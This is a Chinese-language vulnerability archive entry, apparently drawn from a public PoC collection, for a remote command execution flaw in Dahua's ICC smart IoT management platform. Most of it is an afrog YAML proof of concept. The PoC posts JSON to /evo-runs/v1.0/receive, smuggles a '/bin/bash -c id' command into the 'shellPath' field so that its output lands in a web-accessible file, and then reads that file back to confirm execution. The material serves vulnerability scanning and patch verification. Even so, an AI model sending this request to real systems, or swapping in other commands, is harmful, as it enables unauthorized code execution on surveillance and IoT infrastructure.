---
title: 'dahua-zhinengwulian-evo-runsv1-0receive-rce: 大华智能物联管理平台evo-runs/v1.0/receive接口存在远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: dahua-zhinengwulian-evo-runs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhinengwulian-evo-runsv1-0receive-rce.yaml
biupoc_url: https://poc.biu.life/ti/JSR0l2SfFi-_gZFkBk1VLGyNnGQlZcTBUiSzbwZKL0TCsQBYduZx2dgvAYOvK9rpwTsKWobTbZx2akeSw7Cqcnayl_zdzdaIJgIPwIKgGfEm6A5DXtZXpWVMbYqQEkHyYkIBlD1J5ruYcuuJExUVfHsP0YF3ygq-5WfYiQccL1qv94H6CUtx347HXKRYgwUNKn-XV4OG2Q
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00420
- https://cn-sec.com/archives/4357593.html
- https://www.cnblogs.com/Domren/articles/19010351
- https://cn-sec.com/archives/4692009.html
- https://cn-sec.com/archives/tag/%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0
- https://blog.csdn.net/yxr520yj/article/details/144996039
- https://comate.baidu.com/zh/page/d52usn0ek14
- https://cn-sec.com/archives/2748897.html
---

# dahua-zhinengwulian-evo-runsv1-0receive-rce: 大华智能物联管理平台evo-runs/v1.0/receive接口存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JSR0l2SfFi-_gZFkBk1VLGyNnGQlZcTBUiSzbwZKL0TCsQBYduZx2dgvAYOvK9rpwTsKWobTbZx2akeSw7Cqcnayl_zdzdaIJgIPwIKgGfEm6A5DXtZXpWVMbYqQEkHyYkIBlD1J5ruYcuuJExUVfHsP0YF3ygq-5WfYiQccL1qv94H6CUtx347HXKRYgwUNKn-XV4OG2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dahua-zhinengwulian-evo-runs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华ICC智能物联综合管理平台对技术组件进行模块化和松耦合，将解决方案分层分级，提高面向智慧物联的数据接入与生态合作能力。该系统存在任意文件读取漏洞，会造成敏感信息泄露。大华智能物联管理平台evo-runs/v1.0/push和evo-runs/v1.0/receive接口存在远程命令执行漏洞

## PoC

```yaml
id: dahua-zhinengwulian-evo-runsv1-0receive-rce

info:
  name: 大华智能物联管理平台evo-runs/v1.0/receive接口存在远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    大华ICC智能物联综合管理平台对技术组件进行模块化和松耦合，将解决方案分层分级，提高面向智慧物联的数据接入与生态合作能力。该系统存在任意文件读取漏洞，会造成敏感信息泄露。大华智能物联管理平台evo-runs/v1.0/push和evo-runs/v1.0/receive接口存在远程命令执行漏洞
  reference:
    - https://cn-sec.com/archives/4357593.html
  tags: dahua,rce
  created: 2025/08/18

set:
  hostname: request.url.host
  randstr: randomLowercase(8)

rules:
  r0:
    request:
      method: POST
      path: /evo-runs/v1.0/receive
      headers:
        Content-Type: application/json
        X-Subject-Headerflag: ADAPT
      body: |
        {   "method": "agent.ossm.mapping.config",   "info": {     "configure": "abcd",     "filePath": "haha",     "paramMap": {       "shellPath": "/bin/bash -c id>/opt/evoWpms/static/{{randstr}}.txt",       "filePath": "abc"     },     "requestIp": ""   }  }
    expression: >-
      response.status == 200 && response.raw.bcontains(b"success") && response.raw.bcontains(b"true")
  r1:
    request:
      method: GET
      path: /static/{{randstr}}.txt
    expression: >-
      response.status == 200 && 
      "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.raw)

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dahua-zhinengwulian-evo-runsv1-0receive-rce-大华智能物联管理平台evo-runs-v1-0-receive接口存在远程命令执行漏洞.yaml`](../../pocs/2025/2025_dahua-zhinengwulian-evo-runsv1-0receive-rce-大华智能物联管理平台evo-runs-v1-0-receive接口存在远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhinengwulian-evo-runsv1-0receive-rce.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00420
- https://cn-sec.com/archives/4357593.html
- https://www.cnblogs.com/Domren/articles/19010351
- https://cn-sec.com/archives/4692009.html
- https://cn-sec.com/archives/tag/%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0
- https://blog.csdn.net/yxr520yj/article/details/144996039
- https://comate.baidu.com/zh/page/d52usn0ek14
- https://cn-sec.com/archives/2748897.html
